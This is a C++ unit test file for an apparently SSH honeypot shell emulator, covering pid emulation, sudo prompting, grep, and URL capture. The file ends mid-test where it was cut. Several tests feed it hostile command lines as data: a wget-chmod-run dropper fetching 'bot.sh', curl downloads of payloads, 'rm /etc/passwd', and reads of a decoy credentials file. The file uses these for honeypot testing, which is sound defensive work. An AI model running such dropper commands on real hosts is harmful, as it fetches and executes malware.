#include <arapuca/core/limits.hpp>
#include <arapuca/core/persona_state.hpp>
#include <arapuca/ssh/shell.hpp>

#include "command_lookup_probe.hpp"

#include <gtest/gtest.h>

#include <algorithm>
#include <atomic>
#include <chrono>
#include <filesystem>
#include <memory>
#include <string>
#include <thread>
#include <vector>

namespace {

using arapuca::ssh::CommandRegistry;
using arapuca::ssh::Shell;
using arapuca::ssh::ShellContext;
using arapuca::ssh::Vfs;

const CommandRegistry& registry() {
    static const CommandRegistry kInstance = CommandRegistry::standard();
    return kInstance;
}

ShellContext context(const std::string& user = "root") {
    ShellContext ctx;
    ctx.username = user;
    ctx.cwd = user == "root" ? "/root" : "/home/" + user;
    ctx.vfs = Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/filesystem.yaml");
    return ctx;
}

Shell shell(const std::string& user = "root") {
    return {registry(), context(user)};
}

std::string run(Shell& sh, const std::string& line) {
    return sh.execute(line).output;
}

// Each SSH session has its own sshd and shell pids, and ps, $$, $PPID,
// kill and /proc/loadavg all show the same ones.
TEST(ShellContext, ASessionShowsItsOwnPids) {
    ShellContext ctx = context();
    arapuca::ssh::assign_session_pids(ctx, 52310);
    Shell sh(registry(), std::move(ctx));
    EXPECT_EQ(run(sh, "echo $$ $PPID"), "52312 52310\n");
    // echo is a bash builtin and runs inside the shell, with no fork and
    // no pid, so ps is the first child and runs as 52378.
    EXPECT_EQ(run(sh, "ps"),
              "    PID TTY          TIME CMD\n"
              "  52312 pts/0    00:00:00 bash\n"
              "  52378 pts/0    00:00:00 ps\n");
    EXPECT_NE(run(sh, "ps aux").find("root       52310  0.0"), std::string::npos);
    EXPECT_EQ(run(sh, "kill -0 52310 52312; echo $?; kill -0 41124; echo $?"),
              "0\nbash: kill: (41124) - No such process\n1\n");
    // The load drifts with the host clock; the task count and the last
    // pid are the session's own.
    const std::string loadavg = run(sh, "cat /proc/loadavg");
    EXPECT_TRUE(loadavg.starts_with("0.")) << loadavg;
    EXPECT_TRUE(loadavg.ends_with(" 1/188 52380\n")) << loadavg;
}

// H11: a foreground program takes the next pid in bash too, not just in
// the BusyBox persona: two in a row never share one, and the pid
// /proc/self/status names is the one the command itself ran as.
TEST(ShellContext, ForegroundCommandsTakeDistinctPids) {
    ShellContext ctx = context();
    arapuca::ssh::assign_session_pids(ctx, 52310);
    Shell sh(registry(), std::move(ctx));
    EXPECT_EQ("Pid:\t52378\n", run(sh, "grep '^Pid:' /proc/self/status"));
    EXPECT_EQ("Pid:\t52379\n", run(sh, "grep '^Pid:' /proc/self/status"));
}

// A bash builtin runs inside the shell: it takes no pid, so the next
// program still gets the first free one, and the Ubuntu persona never
// gets the device's per-process /proc entries, whose exe is BusyBox.
TEST(ShellContext, BashBuiltinsTakeNoPidAndProcStaysUbuntu) {
    ShellContext ctx = context();
    arapuca::ssh::assign_session_pids(ctx, 52310);
    Shell sh(registry(), std::move(ctx));
    EXPECT_EQ("", run(sh, ":; true; echo -n; cd ."));
    EXPECT_EQ("Pid:\t52378\n", run(sh, "grep '^Pid:' /proc/self/status"));
    EXPECT_EQ(std::string::npos, run(sh, "ls -l /proc/self/exe; ls /proc").find("busybox"));
    EXPECT_EQ(std::string::npos, run(sh, "ls /proc").find("52378"));
}

// An SSH session reserves its sshd's pid, as a Telnet session reserves
// its device processes: allocation never hands it to a child, even
// wrapped back onto it.
TEST(ShellContext, SshSessionReservesItsSshdPid) {
    ShellContext ctx = context();
    arapuca::ssh::assign_session_pids(ctx, 52310);
    ASSERT_GT(ctx.reserved_pids.size(), 1U);
    EXPECT_EQ(52310, ctx.reserved_pids.front());
    ctx.next_pid = 52310;
    EXPECT_EQ(52311, ctx.allocate_pid().value_or(-1));
}

// A device's static daemons keep their pids, and allocation wraps at
// the highest pid the way the kernel does instead of counting past it.
TEST(ShellContext, PidAllocationSkipsReservedPidsAndWrapsAtPidMax) {
    ShellContext context;
    context.pid = 32765;
    context.persona = arapuca::ssh::Persona::Busybox;
    context.next_pid = 32766;
    context.reserved_pids = {300, 301};
    EXPECT_EQ(32766, context.allocate_pid().value_or(-1));
    EXPECT_EQ(32767, context.allocate_pid().value_or(-1));
    EXPECT_EQ(302, context.allocate_pid().value_or(-1));
    context.next_pid = 409;
    context.reserved_pids = {409, 418};
    EXPECT_EQ(410, context.allocate_pid().value_or(-1));
}

// kill must still know a child of this shell once allocation has wrapped.
TEST(ShellContext, ChildPidsAreKnownAcrossAWrap) {
    ShellContext context;
    context.persona = arapuca::ssh::Persona::Busybox;
    context.pid = 32700;
    context.first_child_pid = 32701;
    context.next_pid = 32701;
    EXPECT_FALSE(context.allocated_child_pid(32701));
    for (int i = 0; i < 70; ++i) {
        (void)context.allocate_pid();
    }
    EXPECT_TRUE(context.allocated_child_pid(32767));
    EXPECT_TRUE(context.allocated_child_pid(301));
    EXPECT_FALSE(context.allocated_child_pid(context.next_pid));
    EXPECT_FALSE(context.allocated_child_pid(1000));
}

TEST(Shell, PipefailReportsTheFailedStage) {
    auto sh = shell();
    EXPECT_EQ("1 1 0\n", run(sh, "set -o pipefail; false | true; echo $? ${PIPESTATUS[*]}"));
}

// A nounset failure used to return 127 in a script. Real bash exits 1 for
// it, in a script file and on stdin alike, verified on this machine.
TEST(Shell, NounsetFailureIsOneInAScript) {
    ShellContext ctx = context();
    ctx.interactive = false;
    Shell sh(registry(), std::move(ctx));
    const auto result = sh.execute("set -u; echo $UNSET_VAR_XYZ; echo after");
    EXPECT_EQ(1, result.status);
    EXPECT_EQ("bash: line 1: UNSET_VAR_XYZ: unbound variable\n", result.error);
    EXPECT_TRUE(result.output.empty());
    // Interactive keeps 1 too, and the session goes on.
    auto live = shell();
    EXPECT_EQ(1, live.execute("set -u; echo $UNSET_VAR_XYZ").status);
    EXPECT_EQ("after\n", run(live, "echo after"));
}

// Real bash shares the filesystem with its subshells: a file a subshell,
// a pipeline stage, a background job or a command substitution creates
// stays, while its variables and working directory do not leak back.
// Verified against bash on this machine before pinning it here.
TEST(Shell, SubshellSharesTheFilesystemButNotShellState) {
    auto sh = shell();
    EXPECT_EQ("hi\n",
              run(sh,
                  "(echo hi > /tmp/subshell.txt; cd /tmp; X=from_subshell); "
                  "cat /tmp/subshell.txt"));
    EXPECT_EQ("unset\n", run(sh, "echo ${X-unset}"));
    EXPECT_EQ("/root\n", run(sh, "pwd"));
}

// Redirections written on a function definition apply on every call,
// as in bash, and nothing is created at definition time. Verified
// against real bash before pinning it here.
TEST(Shell, FunctionDefinitionRedirectsApplyOnEveryCall) {
    auto sh = shell();
    EXPECT_EQ("hi\n", run(sh, "f() { echo hi; } > /tmp/fn_out; f; cat /tmp/fn_out"));
    EXPECT_EQ("hi\n", run(sh, "f; cat /tmp/fn_out"));
    EXPECT_EQ("yo\nyo\n", run(sh, "g() { echo yo; } >> /tmp/fn_out2; g; g; cat /tmp/fn_out2"));
    EXPECT_EQ("1\n", run(sh, "h() { echo hey; } > /tmp/fn_out3; test -f /tmp/fn_out3; echo $?"));
    EXPECT_EQ("hey\n", run(sh, "h; cat /tmp/fn_out3"));
    // The definition's redirect wins over the call's, applied innermost.
    EXPECT_EQ("", run(sh, "h > /tmp/fn_out4; cat /tmp/fn_out4"));
    EXPECT_EQ("hey\n", run(sh, "cat /tmp/fn_out3"));
    EXPECT_EQ("got:abc\n",
              run(sh,
                  "printf 'abc\\n' > /tmp/fn_in; "
                  "r() { read x; echo got:$x; } < /tmp/fn_in; r"));
}

TEST(Shell, PipelineStageAndBackgroundJobKeepTheirFiles) {
    auto sh = shell();
    EXPECT_EQ("hi\n", run(sh, "echo hi > /tmp/pipe.txt | cat; cat /tmp/pipe.txt"));
    run(sh, "echo yo > /tmp/bg.txt &");
    EXPECT_EQ("yo\n", run(sh, "cat /tmp/bg.txt"));
    EXPECT_EQ("hi\n", run(sh, "x=$(echo hi > /tmp/cmdsubst.txt); cat /tmp/cmdsubst.txt"));
}

TEST(Shell, StoresShellOptionsAndLimits) {
    auto sh = shell();
    EXPECT_EQ("0077\n64\n0\n",
              run(sh,
                  "umask 077; umask; ulimit -n 64; ulimit -n; "
                  "shopt -s nullglob; shopt -q nullglob; echo $?"));
}

TEST(Shell, DisownRemovesOnlyTheSelectedBackgroundJob) {
    auto sh = shell();
    run(sh, "true & first=$!; false & second=$!");
    EXPECT_EQ("41190\n41191\n", run(sh, "jobs -p"));
    EXPECT_EQ(0, sh.execute("disown %1").status);
    EXPECT_EQ("41191\n", run(sh, "jobs -p"));
    EXPECT_EQ(127, sh.execute("wait \"$first\"").status);
    EXPECT_EQ(1, sh.execute("wait \"$second\"").status);
    EXPECT_EQ(0, sh.execute("disown -a").status);
    EXPECT_EQ("", run(sh, "jobs -p"));
}

// kill used to check the pid and change nothing, so the job it killed was
// still listed. A fatal signal ends it; a stop or a continue does not.
TEST(Shell, KillEndsTheJobOnlyForAFatalSignal) {
    auto sh = shell();
    run(sh, "true & first=$!; true & second=$!");
    EXPECT_EQ(0, sh.execute("kill -STOP \"$first\"").status);
    EXPECT_EQ("41190\n41191\n", run(sh, "jobs -p"));
    EXPECT_EQ(0, sh.execute("kill \"$first\"").status);
    EXPECT_EQ("41191\n", run(sh, "jobs -p"));
    EXPECT_EQ(0, sh.execute("kill -s KILL \"$second\"").status);
    EXPECT_EQ("", run(sh, "jobs -p"));
}

// The history is capped in bytes as well as in lines, so long lines cannot
// make one session hold megabytes outside the process memory cap.
TEST(Shell, HistoryIsCappedInBytes) {
    auto sh = shell();
    const std::string line = "echo " + std::string(4000, 'a');
    for (int i = 0; i < 200; ++i) {
        (void)sh.execute(line);
    }
    const auto& context = sh.context();
    EXPECT_LE(context.history_bytes, arapuca::limits::kMaxHistoryBytes);
    EXPECT_LT(context.history.size(), 200U);
    std::size_t bytes = 0;
    for (const auto& entry : context.history) {
        bytes += entry.size();
    }
    EXPECT_EQ(bytes, context.history_bytes);
    (void)sh.execute("history -c");
    EXPECT_EQ(0U, sh.context().history_bytes);
}

// Output past the per line cap is cut without a marker on the terminal, as
// a pipe would be, but the result says so for the event.
TEST(Shell, CutOutputIsFlagged) {
    auto sh = shell();
    const auto big = sh.execute("seq 1 40000");
    EXPECT_TRUE(big.output_truncated);
    EXPECT_FALSE(sh.execute("echo small").output_truncated);
}

// 02-P06: a one shot command keeps standard error apart, and a cut there
// is flagged too; the text still carries no marker.
TEST(Shell, CutErrorIsFlagged) {
    auto ctx = context();
    ctx.interactive = false;
    Shell sh(registry(), std::move(ctx));
    const auto big = sh.execute("seq 1 40000 >&2");
    EXPECT_TRUE(big.error_truncated);
    EXPECT_FALSE(big.output_truncated);
    EXPECT_EQ(big.error.size(), Shell::kMaxOutputBytes);
    EXPECT_TRUE(big.error.starts_with("1\n2\n"));
    EXPECT_EQ(big.error.find("truncat"), std::string::npos);
    EXPECT_FALSE(sh.execute("echo small >&2").error_truncated);
}

// --include used to be split into letters and turned on -i, -n, -c, -l and
// -x at once. Long options are read whole, and an unknown one is refused.
TEST(Shell, GrepReadsLongOptionsWhole) {
    auto sh = shell();
    // One option, not -i -n -c -l -x: and grep 3 filters command-line files
    // with it too, so *.txt skips /etc/passwd.
    EXPECT_EQ("root:x:0:0:root:/root:/bin/bash\n",
              run(sh, "grep --include='pass*' ^root /etc/passwd"));
    EXPECT_EQ("", run(sh, "grep --include='*.txt' ^root /etc/passwd"));
    EXPECT_EQ("1\n", run(sh, "grep --count ^root: /etc/passwd"));
    const auto unknown = sh.execute("grep --frobnicate x /etc/passwd");
    EXPECT_EQ(2, unknown.status);
    EXPECT_NE(std::string::npos, unknown.output.find("unrecognized option '--frobnicate'"));
}

// A file that cannot be read makes the status 2 even when another matched,
// except with -q and a match.
TEST(Shell, GrepKeepsTheErrorStatus) {
    auto sh = shell();
    EXPECT_EQ(2, sh.execute("grep root /etc/passwd /nope").status);
    EXPECT_EQ(0, sh.execute("grep -q root /etc/passwd /nope").status);
    EXPECT_EQ(1, sh.execute("grep zzzz-not-there /etc/passwd").status);
}

TEST(Shell, FailglobAbortsExpansionAndCanBeDisabled) {
    auto sh = shell();
    EXPECT_EQ(0, sh.execute("shopt -s failglob").status);
    EXPECT_EQ("shopt -s failglob\n", run(sh, "shopt -p failglob"));
    const auto failed = sh.execute("echo /definitely-absent/*; echo sentinel");
    EXPECT_EQ(1, failed.status);
    EXPECT_NE(std::string::npos, failed.output.find("no match: /definitely-absent/*"));
    EXPECT_EQ(std::string::npos, failed.output.find("sentinel"));
    EXPECT_EQ("/definitely-absent/*\n", run(sh, "shopt -u failglob; echo /definitely-absent/*"));
}

TEST(Shell, ComparesVirtualModificationTimesAndInodes) {
    auto sh = shell();
    EXPECT_EQ("yes\n",
              run(sh,
                  "touch a; touch b; ln b c; "
                  "test b -nt a && test a -ot b && test b -ef c && echo yes"));
}

// H19: the fixture files carry their own mtimes (/dev/null is Nov 2,
// /usr/bin/cat Mar 23 2022), so -nt and -ot read them, and two files
// from the same Mar 23 batch are neither newer nor older than each
// other. -ef follows links: awk is /etc/alternatives/awk is mawk.
TEST(Shell, ComparesFixtureModificationTimesAndSymlinkIdentity) {
    auto sh = shell();
    EXPECT_EQ("yes\n",
              run(sh,
                  "test /dev/null -nt /usr/bin/cat && test /usr/bin/cat -ot /dev/null && "
                  "echo yes"));
    EXPECT_EQ("1\n", run(sh, "test /usr/bin/cat -nt /usr/bin/ls; echo $?"));
    EXPECT_EQ("1\n", run(sh, "test /usr/bin/cat -ot /usr/bin/ls; echo $?"));
    EXPECT_EQ("1\n", run(sh, "test /usr/bin/cat -nt /usr/bin/cat; echo $?"));
    EXPECT_EQ("yes\n", run(sh, "test /usr/bin/awk -ef /usr/bin/mawk && echo yes"));
    EXPECT_EQ("1\n", run(sh, "test /usr/bin/cat -ef /usr/bin/ls; echo $?"));
    // A file made in this session is newer than every fixture file.
    EXPECT_EQ("yes\n",
              run(sh,
                  "touch /tmp/new; test /tmp/new -nt /usr/bin/cat && "
                  "test /usr/bin/cat -ot /tmp/new && echo yes"));
}

TEST(Shell, GrepUsesPatternFilesAndShowsContext) {
    auto sh = shell();
    EXPECT_EQ("1-a\n2:b\n3-c\n",
              run(sh,
                  "echo b > patterns; "
                  "printf 'a\\nb\\nc\\n' | grep -n -C1 -f patterns"));
}

// --- prompt ---------------------------------------------------------------

TEST(Shell, RootPromptUsesHash) {
    EXPECT_EQ("root@srv-web-03:~# ", shell().prompt());
}

TEST(Shell, NonRootPromptUsesDollar) {
    EXPECT_EQ("deploy@srv-web-03:~$ ", shell("deploy").prompt());
}

TEST(Shell, PromptAbbreviatesHome) {
    auto sh = shell("deploy");
    run(sh, "cd /etc");
    EXPECT_EQ("deploy@srv-web-03:/etc$ ", sh.prompt());
}

// --- navigation -----------------------------------------------------------

TEST(Shell, PwdAndCd) {
    auto sh = shell();
    EXPECT_EQ("/root\n", run(sh, "pwd"));
    run(sh, "cd /etc/ssh");
    EXPECT_EQ("/etc/ssh\n", run(sh, "pwd"));
    run(sh, "cd ..");
    EXPECT_EQ("/etc\n", run(sh, "pwd"));
}

TEST(Shell, CdToAMissingDirectoryFails) {
    auto sh = shell();
    const auto result = sh.execute("cd /nonexistent");
    EXPECT_NE(std::string::npos, result.output.find("No such file or directory"));
    EXPECT_NE(0, result.status);
}

TEST(Shell, CdToAFileFails) {
    auto sh = shell();
    EXPECT_NE(std::string::npos, run(sh, "cd /etc/passwd").find("Not a directory"));
}

// A traversal cannot leave the virtual tree, no matter how many levels up it
// asks for.
TEST(Shell, CannotEscapeTheRoot) {
    auto sh = shell();
    run(sh, "cd ../../../../../../../..");
    EXPECT_EQ("/\n", run(sh, "pwd"));
}

TEST(Shell, BareCdGoesHome) {
    auto sh = shell("deploy");
    run(sh, "cd /etc");
    run(sh, "cd");
    EXPECT_EQ("/home/deploy\n", run(sh, "pwd"));
}

// --- reading --------------------------------------------------------------

TEST(Shell, CatReadsTheFakeFilesystem) {
    auto sh = shell();
    const std::string out = run(sh, "cat /etc/passwd");
    EXPECT_NE(std::string::npos, out.find("root:x:0:0"));
    EXPECT_NE(std::string::npos, out.find("deploy"));
}

TEST(Shell, CatOnTheDecoyCredentials) {
    auto sh = shell();
    EXPECT_NE(std::string::npos, run(sh, "cat /opt/app/.env").find("DB_PASSWORD"));
}

TEST(Shell, CatOnAMissingFile) {
    auto sh = shell();
    const auto result = sh.execute("cat /etc/nothing");
    EXPECT_NE(std::string::npos, result.output.find("No such file or directory"));
    EXPECT_EQ(1, result.status);
}

TEST(Shell, LsPlainAndLong) {
    auto sh = shell();
    EXPECT_NE(std::string::npos, run(sh, "ls /etc").find("passwd"));

    const std::string long_form = run(sh, "ls -l /etc");
    EXPECT_NE(std::string::npos, long_form.find("total "));
    EXPECT_NE(std::string::npos, long_form.find("root"));
    EXPECT_NE(std::string::npos, long_form.find("passwd"));
}

TEST(Shell, LsHidesDotFilesWithoutMinusA) {
    auto sh = shell("deploy");
    EXPECT_EQ(std::string::npos, run(sh, "ls /home/deploy").find(".bashrc"));
    EXPECT_NE(std::string::npos, run(sh, "ls -a /home/deploy").find(".bashrc"));
}

TEST(Shell, GrepFindsInAFakeFile) {
    auto sh = shell();
    EXPECT_NE(std::string::npos, run(sh, "grep root /etc/passwd").find("root:x:0:0"));
}

// --- identity -------------------------------------------------------------

TEST(Shell, WhoamiAndId) {
    auto root = shell();
    EXPECT_EQ("root\n", run(root, "whoami"));
    EXPECT_NE(std::string::npos, run(root, "id").find("uid=0(root)"));

    auto deploy = shell("deploy");
    EXPECT_EQ("deploy\n", run(deploy, "whoami"));
    EXPECT_NE(std::string::npos, run(deploy, "id").find("uid=1000(deploy)"));
}

TEST(Shell, UnameVariants) {
    auto sh = shell();
    EXPECT_EQ("Linux\n", run(sh, "uname"));
    EXPECT_NE(std::string::npos, run(sh, "uname -a").find("GNU/Linux"));
    EXPECT_NE(std::string::npos, run(sh, "uname -a").find("srv-web-03"));
    EXPECT_EQ("x86_64\n", run(sh, "uname -m"));
}

// --- unknown commands -----------------------------------------------------

// The error has to be the one bash gives. Anything else reads as a trap.
TEST(Shell, UnknownCommandLooksLikeBash) {
    auto sh = shell();
    const auto result = sh.execute("definitelynotacommand --flag");
    EXPECT_EQ("bash: definitelynotacommand: command not found\n", result.output);
    EXPECT_EQ(127, result.status);
    ASSERT_EQ(1U, result.unknown_commands.size());
    EXPECT_EQ("definitelynotacommand", result.unknown_commands.front());
}

TEST(Shell, UnknownCommandsAreReportedForAlerting) {
    auto sh = shell();
    const auto result = sh.execute("foo; bar; ls");
    EXPECT_EQ(2U, result.unknown_commands.size());
}

// One unknown command typed twice is one unknown command: the count is of
// distinct names, so the classifier's typo signal is not inflated by
// repetition. Case is preserved (`FOO` is not `foo`, lookup is case
// sensitive), and a slashed spelling (`/bin/foo`, `./foo`) never reaches
// the unknown list at all: run_path answers "No such file" first.
TEST(Shell, UnknownCommandsAreCountedOncePerDistinctName) {
    auto sh = shell();
    const auto result = sh.execute("foo; foo; /bin/foo; ./foo; FOO; bar");
    ASSERT_EQ(3U, result.unknown_commands.size());
    EXPECT_EQ("foo", result.unknown_commands[0]);
    EXPECT_EQ("FOO", result.unknown_commands[1]);
    EXPECT_EQ("bar", result.unknown_commands[2]);
}

// --- separators -----------------------------------------------------------

TEST(Shell, AndStopsOnFailure) {
    auto sh = shell();
    const auto result = sh.execute("cd /nonexistent && whoami");
    EXPECT_EQ(std::string::npos, result.output.find("root\n"));
}

TEST(Shell, AndContinuesOnSuccess) {
    auto sh = shell();
    EXPECT_NE(std::string::npos, sh.execute("cd /etc && pwd").output.find("/etc"));
}

TEST(Shell, OrRunsOnlyAfterFailure) {
    auto sh = shell();
    EXPECT_NE(std::string::npos, sh.execute("cd /nonexistent || whoami").output.find("root"));

    // Compared exactly rather than searched: pwd prints "/root", which
    // contains the text whoami would have printed.
    EXPECT_EQ("/root\n", sh.execute("pwd || whoami").output);
}

TEST(Shell, SemicolonAlwaysContinues) {
    auto sh = shell();
    EXPECT_NE(std::string::npos, sh.execute("cd /nonexistent; whoami").output.find("root"));
}

// --- the dropper path -----------------------------------------------------

// The shape the capture engine keys on, and the single most valuable thing a
// honeypot sees.
TEST(Shell, DropperOneLinerIsHandledAndTheUrlExtracted) {
    auto sh = shell();
    const auto result =
        sh.execute("cd /tmp; wget http://198.51.100.9/bot.sh; chmod +x bot.sh; ./bot.sh");

    ASSERT_EQ(1U, result.urls.size());
    EXPECT_EQ("http://198.51.100.9/bot.sh", result.urls.front());
    EXPECT_NE(std::string::npos, result.output.find("saved"));
    // The downloaded file exists afterwards, so a later `ls` is consistent.
    EXPECT_TRUE(sh.context().vfs.exists("/tmp/bot.sh"));
}

TEST(Shell, CurlUrlIsExtracted) {
    auto sh = shell();
    const auto result = sh.execute("curl -sO https://example.com/payload.bin");
    ASSERT_EQ(1U, result.urls.size());
    EXPECT_EQ("https://example.com/payload.bin", result.urls.front());
}

TEST(Shell, SeveralUrlsOnOneLine) {
    auto sh = shell();
    const auto result = sh.execute("wget http://a.example/1.sh; curl -O http://b.example/2.sh");
    EXPECT_EQ(2U, result.urls.size());
}

TEST(Shell, WgetWithoutUrlFails) {
    auto sh = shell();
    const auto result = sh.execute("wget");
    EXPECT_TRUE(result.urls.empty());
    EXPECT_NE(0, result.status);
}

// --- session local writes -------------------------------------------------

TEST(Shell, CreatedFilesPersistWithinTheSession) {
    auto sh = shell();
    run(sh, "cd /tmp");
    run(sh, "touch marker");
    EXPECT_NE(std::string::npos, run(sh, "ls /tmp").find("marker"));
}

TEST(Shell, RemovalWorksAndIsSessionLocal) {
    auto sh = shell();
    run(sh, "rm /etc/passwd");
    EXPECT_NE(std::string::npos, run(sh, "cat /etc/passwd").find("No such file"));

    // A second session sees the original machine again.
    auto fresh = shell();
    EXPECT_NE(std::string::npos, run(fresh, "cat /etc/passwd").find("root:x:0:0"));
}

// --- privilege ------------------------------------------------------------

// deploy is in the sudo group /etc/group names, so sudo asks for a
// password and runs the command; a login outside the group is refused
// the way sudoers refuses it. The two used to disagree: the group said
// deploy could, sudo said nobody could.
TEST(Shell, SudoFollowsTheSudoGroup) {
    auto sh = shell("deploy");
    EXPECT_NE(std::string::npos, run(sh, "sudo -l").find("(ALL : ALL) ALL"));
    EXPECT_EQ("[sudo] password for deploy: ", run(sh, "sudo id"));
    EXPECT_NE(std::string::npos, run(sh, "deploy-password").find("uid=0(root)"));
    auto guest = shell("guest");
    const auto refused = guest.execute("sudo id");
    EXPECT_NE(std::string::npos, (refused.output + refused.error).find("not in the sudoers file"));
}

// The rest of the line waits for the password: it used to run before
// the prompt was answered, and a second sudo overwrote the first.
TEST(Shell, SudoRunsTheRestOfTheLineAfterThePassword) {
    auto sh = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ", run(sh, "sudo id; echo after"));
    const std::string out = run(sh, "deploy-password");
    EXPECT_LT(out.find("uid=0(root)"), out.find("after")) << out;

    auto chained = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ", run(chained, "sudo false && echo yes || echo no"));
    EXPECT_EQ("no\n", run(chained, "deploy-password"));

    // The password typed for the first sudo holds for the second, as
    // sudo's 15 minute timestamp has it: one prompt, both commands.
    auto twice = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ", run(twice, "sudo id; sudo whoami"));
    const std::string first = run(twice, "deploy-password");
    EXPECT_EQ("uid=0(root) gid=0(root) groups=0(root)\nroot\n", first);
    EXPECT_EQ("root\n", run(twice, "sudo whoami"));
    EXPECT_EQ("", run(twice, "sudo -k"));
    EXPECT_EQ("[sudo] password for deploy: ", run(twice, "sudo whoami"));
    EXPECT_EQ("root\n", run(twice, "deploy-password"));
}

// A sudo inside a pipeline, if, loop, subshell or $(...) cannot be cut off
// and resumed there: the whole line waits for the password and then runs
// whole, every stage and every iteration of it.
TEST(Shell, SudoInsideACompoundCommandRunsTheWholeLine) {
    auto piped = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ", run(piped, "sudo cat /etc/hostname | tr a-z A-Z"));
    EXPECT_EQ("SRV-WEB-03\n", run(piped, "deploy-password"));

    auto branch = shell("deploy");
    // What ran before the sudo is shown before the prompt, as a
    // terminal shows it, and is not repeated after the password.
    EXPECT_EQ("before\n[sudo] password for deploy: ",
              run(branch, "echo before; if sudo true; then echo ok; fi"));
    EXPECT_EQ("ok\n", run(branch, "deploy-password"));

    auto loop = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ",
              run(loop, "for u in root deploy; do sudo -u $u whoami; done"));
    EXPECT_EQ("root\ndeploy\n", run(loop, "deploy-password"));

    auto sub = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ", run(sub, "echo \"me: $(sudo whoami)\""));
    EXPECT_EQ("me: root\n", run(sub, "deploy-password"));

    // Three wrong passwords: the line still runs, its sudo failing.
    auto refused = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ",
              run(refused, "if sudo true; then echo ok; else echo no; fi"));
    run(refused, "");
    run(refused, "");
    const std::string out = run(refused, "");
    EXPECT_EQ("sudo: 3 incorrect password attempts\nno\n", out);

    // A line that never reaches its sudo never asks.
    auto skipped = shell("deploy");
    EXPECT_EQ("", run(skipped, "if false; then sudo id; fi"));
}

// The rest of a line runs after three wrong passwords, and what it
// fetches still reaches the capture engine.
TEST(Shell, SudoRefusedThreeTimesKeepsTheRestsUrls) {
    auto sh = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ", run(sh, "sudo x; wget http://198.51.100.7/a.sh"));
    sh.execute("");
    sh.execute("");
    const auto result = sh.execute("");
    ASSERT_EQ(1U, result.urls.size());
    EXPECT_EQ("http://198.51.100.7/a.sh", result.urls.front());
}

// A sudo the line cannot resume from holds the whole line, but its
// effects and output happen once, in order: what ran before the sudo
// is shown before the prompt and is not repeated after the password.
TEST(Shell, HeldSudoLineEffectsAndOutputHappenOnce) {
    auto sh = shell("deploy");
    const std::string prompt = run(sh, "echo A >> /tmp/x; echo before; sudo id | cat; echo after");
    EXPECT_EQ("before\n[sudo] password for deploy: ", prompt);
    const std::string out = run(sh, "deploy-password");
    EXPECT_NE(std::string::npos, out.find("uid=0(root)")) << out;
    EXPECT_NE(std::string::npos, out.find("after")) << out;
    EXPECT_EQ(std::string::npos, out.find("before")) << out;
    EXPECT_EQ("A\n", run(sh, "cat /tmp/x"));
}

// `sudo -k` before a held sudo used to loop for ever: the replay
// cleared the timestamp the password had just set and prompted again.
// Now the answered sudo goes through, and a later -k prompts again
// exactly once, as a real sudo does.
TEST(Shell, HeldSudoAfterForgetDoesNotLoop) {
    auto sh = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ", run(sh, "sudo -k; sudo id | cat"));
    const std::string out = run(sh, "deploy-password");
    EXPECT_NE(std::string::npos, out.find("uid=0(root)")) << out;
    EXPECT_EQ(std::string::npos, out.find("[sudo]")) << out;

    auto twice = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ",
              run(twice, "sudo id | cat; sudo -k; sudo whoami | cat"));
    const std::string first = run(twice, "deploy-password");
    EXPECT_NE(std::string::npos, first.find("uid=0(root)")) << first;
    EXPECT_NE(std::string::npos, first.find("[sudo] password for deploy: ")) << first;
    EXPECT_EQ("root\n", run(twice, "deploy-password"));
}

// Three wrong passwords on a held line: the sudo fails, the rest of
// the line runs once, and the output before the sudo is not repeated.
TEST(Shell, HeldSudoRefusedRunsTheRestOnce) {
    auto sh = shell("deploy");
    EXPECT_EQ("before\n[sudo] password for deploy: ",
              run(sh, "echo before; echo A >> /tmp/x; sudo id | cat; echo after"));
    run(sh, "");
    run(sh, "");
    const std::string out = run(sh, "");
    EXPECT_EQ("sudo: 3 incorrect password attempts\nafter\n", out);
    EXPECT_EQ("A\n", run(sh, "cat /tmp/x"));
}

// Ctrl-C at the prompt: the wrapped command and the rest never run,
// and what ran before the sudo stands.
TEST(Shell, CancelPendingSudoKeepsPrefixEffectsOnly) {
    auto sh = shell("deploy");
    EXPECT_EQ("before\n[sudo] password for deploy: ",
              run(sh, "echo before; echo A >> /tmp/x; sudo id | cat; echo after"));
    sh.cancel_pending_sudo();
    EXPECT_EQ("A\n", run(sh, "cat /tmp/x"));
    EXPECT_EQ("deploy\n", run(sh, "whoami"));
    // The next sudo asks again; nothing is left pending or muted.
    EXPECT_EQ("[sudo] password for deploy: ", run(sh, "sudo whoami"));
    EXPECT_EQ("root\n", run(sh, "deploy-password"));
}

// A barrier sudo in the rest of a plain sudo's line prompts with its
// output in order, and the rest after it still runs.
TEST(Shell, BarrierSudoInTheRestPromptsAndKeepsTheRest) {
    auto sh = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ",
              run(sh, "sudo id; sudo -k; echo mid; sudo whoami | cat; echo after"));
    const std::string first = run(sh, "deploy-password");
    EXPECT_NE(std::string::npos, first.find("uid=0(root)")) << first;
    EXPECT_NE(std::string::npos, first.find("mid\n[sudo] password for deploy: ")) << first;
    const std::string second = run(sh, "deploy-password");
    EXPECT_EQ("root\nafter\n", second);
}

// A loop that forgets the timestamp each iteration prompts each
// iteration, bounded by the loop, not for ever.
TEST(Shell, HeldSudoInALoopPromptsPerIteration) {
    auto sh = shell("deploy");
    EXPECT_EQ("[sudo] password for deploy: ",
              run(sh, "for i in 1 2; do sudo -k; sudo whoami | cat; done"));
    const std::string first = run(sh, "deploy-password");
    EXPECT_NE(std::string::npos, first.find("root\n")) << first;
    EXPECT_NE(std::string::npos, first.find("[sudo] password for deploy: ")) << first;
    EXPECT_EQ("root\n", run(sh, "deploy-password"));
}

// What ran before a held sudo is captured at the prompt, not after the
// password: Ctrl-C or a disconnect there must not lose the prefix's
// URLs and unknown commands, and the replay must not report them a
// second time.
TEST(Shell, HeldSudoPrefixCaptureAtPromptAndReplayDeduplicates) {
    auto sh = shell("deploy");
    const auto prompted =
